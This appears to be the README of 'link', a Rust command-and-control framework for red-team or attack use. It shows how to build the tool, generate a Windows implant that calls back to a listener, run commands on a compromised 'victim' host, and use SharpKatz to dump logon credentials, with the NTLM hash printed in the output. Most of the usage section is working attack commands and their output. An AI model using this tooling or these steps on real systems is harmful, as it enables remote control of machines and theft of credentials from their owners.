## Installation
Rust is required to build link, it can be installed [here](https://www.rust-lang.org/tools/install).

Once rust is installed, link can be built with the following commands:
```
$ git clone https://github.com/postrequest/link
$ cd link/
$ cargo build --release
$ cp target/release/link ~/bin # if you wish to copy link to a folder in PATH
```
### Prerequisites for generating links
For cross compiling links targeting Windows x86_64, mingw64 and mingw64 binutils are required. Please follow the relevant instructions for your preferred Linux distribution.

Install the x86_64-pc-windows-gnu target with the following rustup command.
```
$ rustup target add x86_64-pc-windows-gnu
```
Ensure the cargo config has the following for the x86_64-pc-windows-gnu target.
```
$ cat ~/.cargo/config
[target.x86_64-pc-windows-gnu]
linker = "/usr/bin/x86_64-w64-mingw32-gcc"
ar = "/usr/x86_64-w64-mingw32/bin/ar
```

## Usage
### Starting link 
```
$ ./target/release/link

                                    .-') _       .-. .-')
                                   ( OO ) )      \  ( OO )
 ,--.             ,-.-')       ,--./ ,--,'       ,--. ,--.
 |  |.-')         |  |OO)      |   \ |  |\       |  .'   /
 |  | OO )        |  |  \      |    \|  | )      |      /,
 |  |`-' |        |  |(_/      |  .     |/       |     ' _)
(|  '---.'       ,|  |_.'      |  |\    |        |  .   \
 |      |       (_|  |         |  | \   |        |  |\   \
 `------'         `--'         `--'  `--'        `--' '--'
Start web server (Y/n)?
Please provide bind address (eg: 0.0.0.0:443): 0.0.0.0:8443
🔗 > 
```
### Generating a link
```
🔗 > generate 10.0.2.2:8443
first link build will take time
please wait...
link successfully built
output: link.exe
🔗 >
```
### Interacting with a link
```
🔗 >

🔗 New link: 9981394a48b54969848ba69cc9d20896 (DESKTOP-6FR6M8L\victim@10.0.2.15) 🔗

🔗 > links

[1 Link]

 id                               | type  | platform | who                          | internal ip   | last checkin                         | status
----------------------------------|-------|----------|------------------------------|---------------|--------------------------------------|--------
 9981394a48b54969848ba69cc9d20896 | Ring3 | windows  | DESKTOP-6FR6M8L\victim       | 10.0.2.15     | 2021-02-14 16:21:11.205812832 +11:00 | Active

🔗 > links -i 9981394a48b54969848ba69cc9d20896
(9981394a48b54969848ba69cc9d20896) 🔗 > whoami
(9981394a48b54969848ba69cc9d20896) 🔗 >

Link: 9981394a48b54969848ba69cc9d20896 (DESKTOP-6FR6M8L\victim@10.0.2.15)
Task ID: 4be39516-b785-4009-b397-fdf7179b1d20
Command: whoami
Output:

DESKTOP-6FR6M8L\victim

(9981394a48b54969848ba69cc9d20896) 🔗 > 
```
### Executing SharpCollection tools
```
(9981394a48b54969848ba69cc9d20896) 🔗 > sharp SharpKatz --Command logonpasswords                                                                                                                         [117/815]
could not find tool, at the main menu the following command may help:
sharp init
(9981394a48b54969848ba69cc9d20896) 🔗 > back
🔗 > sharp init
downloading SharpCollection
downloaded
🔗 > links -i 9981394a48b54969848ba69cc9d20896
(9981394a48b54969848ba69cc9d20896) 🔗 > sharp SharpKatz --Command logonpasswords
(9981394a48b54969848ba69cc9d20896) 🔗 >

Link: 9981394a48b54969848ba69cc9d20896 (DESKTOP-6FR6M8L\victim@10.0.2.15)
Task ID: e397ba44-5c9f-4734-b3a4-d2b5970a59c6
Command: sharp SharpKatz --Command logonpasswords
Output:

[*]
[*]                     System Information
[*] ----------------------------------------------------------------------
[*] | Platform: Win32NT                                                  |
[*] ----------------------------------------------------------------------
[*] | Major: 10            | Minor: 0             | Build: 19041         |
[*] ----------------------------------------------------------------------
[*] | Version: Microsoft Windows NT 10.0.19041.0                         |
[*] ----------------------------------------------------------------------
[*]
[*] Authentication Id   : 0;283239 (00000000:00283239)
[*] Session             : Interactive from 1
[*] UserName            : victim
[*] LogonDomain         : DESKTOP-6FR6M8L
[*] LogonServer         : DESKTOP-6FR6M8L
[*] LogonTime           : 2021/02/14 16:17:51
[*] SID                 : S-1-5-21-178190763-3086215798-2254057950-1001
[*]
[*]      Msv
[*]       Domain   : DESKTOP-6FR6M8L
[*]       Username : victim
[*]       LM       : 00000000000000000000000000000000
[*]       NTLM     : 8846f7eaee8fb117ad06bdd830b7586c
[*]       SHA1     : e8f97fba9104d1ea5047948e6dfb67facd9f5b73
[*]       DPAPI    : 00000000000000000000000000000000
[*]
[*]      WDigest
[*]       Hostname : DESKTOP-6FR6M8L
[*]       Username : victim
[*]       Password : [NULL]
[*]
[*]      Kerberos
[*]       Domain   : DESKTOP-6FR6M8L
[*]       Username : victim
[*]       Password : [NULL]
[*]
... output snipped ...
```